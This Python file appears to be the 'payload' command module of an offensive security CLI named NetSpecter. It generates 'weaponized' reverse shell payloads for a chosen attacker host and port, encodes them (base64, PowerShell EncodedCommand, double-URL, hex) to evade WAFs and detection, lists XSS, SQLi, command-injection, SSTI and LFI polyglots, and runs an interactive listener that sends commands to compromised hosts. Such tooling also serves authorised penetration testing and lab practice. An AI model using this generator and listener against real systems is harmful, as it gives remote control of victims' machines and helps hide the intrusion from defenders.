"""
NetSpecter CLI Command: payload.
Weaponized reverse shell generator, evasion encoding, polyglot catalog,
and interactive command-line reverse shell listener.
"""

from __future__ import annotations

import asyncio
from typing import Annotated

import typer
from rich.panel import Panel
from rich.table import Table

from netspecter.cli.ui import console, print_banner
from netspecter.exploit.payloads.generator import ReverseShellGenerator
from netspecter.exploit.payloads.listener import ShellListenerManager
from netspecter.exploit.payloads.models import (
    EncodingType,
    PayloadRequest,
    ShellLanguage,
    ShellPlatform,
    ShellSessionStatus,
    ShellType,
)
from netspecter.exploit.payloads.polyglots import BUILTIN_POLYGLOTS

app = typer.Typer(
    help="NetSpecter Weaponized Reverse Shell & Polyglot Payload Suite.",
    no_args_is_help=True,
)


@app.command(
    name="list", help="List all supported reverse shell languages, encodings, and polyglots."
)
def list_payload_templates_command() -> None:
    """Displays comprehensive tables of supported languages, encodings, and polyglots."""
    print_banner()

    # 1. Languages Table
    lang_table = Table(
        title="Supported Reverse Shell Languages & Environments", border_style="cyan"
    )
    lang_table.add_column("Identifier", style="bold yellow")
    lang_table.add_column("Display Name", style="white")
    lang_table.add_column("Default Shell Binary", style="dim cyan")
    lang_table.add_column("TLS Encryption", style="green")

    for lang in ShellLanguage:
        tls_support = (
            "Yes"
            if lang in (ShellLanguage.PYTHON, ShellLanguage.POWERSHELL, ShellLanguage.SOCAT)
            else "No (TCP/UDP)"
        )
        default_bin = "powershell.exe" if lang == ShellLanguage.POWERSHELL else "/bin/bash"
        lang_table.add_row(lang.value, lang.name.capitalize(), default_bin, tls_support)

    console.print(lang_table)
    console.print()

    # 2. Encodings Table
    enc_table = Table(title="Evasion & Obfuscation Encoders", border_style="magenta")
    enc_table.add_column("Encoding Format", style="bold magenta")
    enc_table.add_column("Use Case", style="white")

    enc_table.add_row("raw", "Standard unencoded execution")
    enc_table.add_row("base64", "Linux base64 pipe decoder (echo ... | base64 -d | sh)")
    enc_table.add_row("powershell_base64", "Windows UTF-16LE -EncodedCommand execution")
    enc_table.add_row("url", "Single URL-encoded for query/body parameters")
    enc_table.add_row("double_url", "Double URL-encoded to bypass reverse proxies & WAFs")
    enc_table.add_row("hex", "Hex-escaped string (\\x41\\x42...)")
    enc_table.add_row("octal", "Octal-escaped string (\\101\\102...)")

    console.print(enc_table)
    console.print()

    # 3. Polyglots Table
    poly_table = Table(title="Built-In Cross-Context Polyglots", border_style="green")
    poly_table.add_column("ID", style="bold yellow")
    poly_table.add_column("Category", style="bold cyan")
    poly_table.add_column("Name", style="white")
    poly_table.add_column("Bypassed Contexts", style="dim white")

    for p in BUILTIN_POLYGLOTS:
        poly_table.add_row(
            p.id, p.category.value.upper(), p.name, f"{len(p.contexts_bypassed)} contexts"
        )

    console.print(poly_table)


@app.command(
    name="generate", help="Generate a customized reverse shell payload with listener command."
)
def generate_payload_command(
    lhost: Annotated[
        str, typer.Option("--lhost", "-i", help="Attacker listening IP or hostname")
    ] = "10.10.14.2",
    lport: Annotated[int, typer.Option("--lport", "-p", help="Attacker listening port")] = 4444,
    language: Annotated[
        str,
        typer.Option(
            "--language", "-l", help="Payload language (bash, powershell, python, php, etc.)"
        ),
    ] = "bash",
    platform: Annotated[
        str, typer.Option("--platform", help="Target OS platform (linux, windows, darwin)")
    ] = "linux",
    shell_type: Annotated[
        str,
        typer.Option(
            "--type", "-t", help="Connection type (reverse_tcp, reverse_udp, reverse_tls)"
        ),
    ] = "reverse_tcp",
    encoding: Annotated[
        str,
        typer.Option(
            "--encode", "-e", help="Obfuscation encoding (raw, base64, url, powershell_base64)"
        ),
    ] = "raw",
    shell_binary: Annotated[
        str, typer.Option("--binary", "-b", help="Target shell binary path")
    ] = "/bin/bash",
) -> None:
    """Generates tailored weaponized payload."""
    print_banner()

    try:
        lang_enum = ShellLanguage(language.lower())
    except ValueError:
        lang_enum = ShellLanguage.BASH

    try:
        plat_enum = ShellPlatform(platform.lower())
    except ValueError:
        plat_enum = ShellPlatform.LINUX

    try:
        stype_enum = ShellType(shell_type.lower())
    except ValueError:
        stype_enum = ShellType.REVERSE_TCP

    try:
        enc_enum = EncodingType(encoding.lower())
    except ValueError:
        enc_enum = EncodingType.RAW

    req = PayloadRequest(
        lhost=lhost,
        lport=lport,
        language=lang_enum,
        platform=plat_enum,
        shell_type=stype_enum,
        encoding=enc_enum,
        shell_binary=shell_binary,
    )

    res = ReverseShellGenerator.generate(req)

    console.print(
        Panel(
            f"[bold cyan]Language:[/bold cyan] {res.language.value.upper()}  |  "
            f"[bold cyan]Platform:[/bold cyan] {res.platform.value.upper()}  |  "
            f"[bold cyan]Type:[/bold cyan] {res.shell_type.value}  |  "
            f"[bold cyan]Encoding:[/bold cyan] {res.encoding.value}\n"
            f"[bold cyan]Target Host:[/bold cyan] [bold yellow]{res.lhost}:{res.lport}[/bold yellow]\n\n"
            f"[bold green]▶ Raw Payload:[/bold green]\n[bold white]{res.raw_payload}[/bold white]\n\n"
            + (
                f"[bold magenta]▶ Encoded / Evasion Payload:[/bold magenta]\n[white]{res.encoded_payload}[/white]\n\n"
                if res.encoding != EncodingType.RAW
                else ""
            )
            + f"[bold yellow]▶ Recommended Listener Command:[/bold yellow]\n[bold green]{res.listener_command}[/bold green]\n\n"
            f"[dim]{res.instructions}[/dim]",
            title="[bold yellow]⚡ WEAPONIZED REVERSE SHELL GENERATOR[/bold yellow]",
            border_style="cyan",
        )
    )


@app.command(
    name="polyglots",
    help="Inspect universal injection polyglots for XSS, SQLi, CMDi, SSTI, and LFI.",
)
def list_polyglots_command(
    category: Annotated[
        str | None,
        typer.Option("--category", "-c", help="Filter by category (xss, sqli, cmdi, ssti, lfi)"),
    ] = None,
) -> None:
    """Lists detailed polyglots with detection bypass explanations."""
    print_banner()

    target_polys = BUILTIN_POLYGLOTS
    if category:
        cat_lower = category.lower()
        target_polys = [p for p in BUILTIN_POLYGLOTS if p.category.value == cat_lower]

    for p in target_polys:
        contexts = "\n".join(f"  • {c}" for c in p.contexts_bypassed)
        console.print(
            Panel(
                f"[bold cyan]Category:[/bold cyan] {p.category.value.upper()}  |  "
                f"[bold cyan]Author:[/bold cyan] {p.author_reference}\n"
                f"[bold white]{p.description}[/bold white]\n\n"
                f"[bold yellow]Payload:[/bold yellow]\n[bold green]{p.payload}[/bold green]\n\n"
                f"[dim cyan]Bypassed Contexts:[/dim cyan]\n{contexts}",
                title=f"[bold yellow]{p.name}[/bold yellow] ({p.id})",
                border_style="green",
            )
        )
        console.print()


@app.command(
    name="listen", help="Start an asynchronous TCP reverse shell listener and interactive terminal."
)
def listen_command(
    port: Annotated[
        int, typer.Option("--port", "-p", help="Port to listen for incoming connections")
    ] = 4444,
    host: Annotated[str, typer.Option("--host", "-h", help="Bind IP address")] = "0.0.0.0",
) -> None:
    """Starts local async reverse shell listener with interactive command prompt."""
    print_banner()
    console.print(
        f"[bold cyan]🎧 Starting NetSpecter TCP Reverse Shell Listener on [bold yellow]{host}:{port}[/bold yellow]...[/bold cyan]"
    )
    console.print("[dim]Waiting for incoming connection. Press Ctrl+C to stop.[/dim]\n")

    manager = ShellListenerManager.get_instance()

    async def _listen_loop() -> None:
        res = await manager.start_listener(port=port, host=host)
        if not res.get("success"):
            console.print(f"[bold red]❌ Failed to bind listener:[/bold red] {res.get('error')}")
            return

        console.print(
            f"[bold green]✔ Listener bound successfully on port {port}. Awaiting shells...[/bold green]"
        )

        # Wait for a session
        while True:
            sessions = [
                s
                for s in manager.list_sessions()
                if s.listener_port == port and s.status == ShellSessionStatus.CONNECTED
            ]
            if sessions:
                sess = sessions[0]
                console.print(
                    f"\n[bold green]⚡ [CONNECTION ESTABLISHED][/bold green] Shell received from [bold yellow]{sess.client_ip}:{sess.client_port}[/bold yellow]!"
                )
                console.print(
                    f"[dim]Session ID: {sess.session_id} | Connected at: {sess.connected_at}[/dim]"
                )
                console.print(
                    "[dim]Type commands below to interact. Type 'exit' to disconnect session.[/dim]\n"
                )

                # Interactive prompt loop
                while sess.status == ShellSessionStatus.CONNECTED:
                    try:
                        # Non-blocking terminal input
                        cmd = await asyncio.to_thread(input, f"netspecter({sess.client_ip})> ")
                        if not cmd:
                            continue
                        if cmd.strip().lower() in ("exit", "quit"):
                            await manager.close_session(sess.session_id)
                            console.print("[bold red]Session closed.[/bold red]")
                            break

                        output = await manager.send_command(sess.session_id, cmd)
                        if output:
                            console.print(output, end="")
                    except (KeyboardInterrupt, EOFError):
                        await manager.close_session(sess.session_id)
                        break

            await asyncio.sleep(0.5)

    try:
        asyncio.run(_listen_loop())
    except KeyboardInterrupt:
        console.print("\n[bold yellow]Stopping listener...[/bold yellow]")
        asyncio.run(manager.stop_listener(port))
        console.print("[bold green]✔ Listener stopped.[/bold green]")
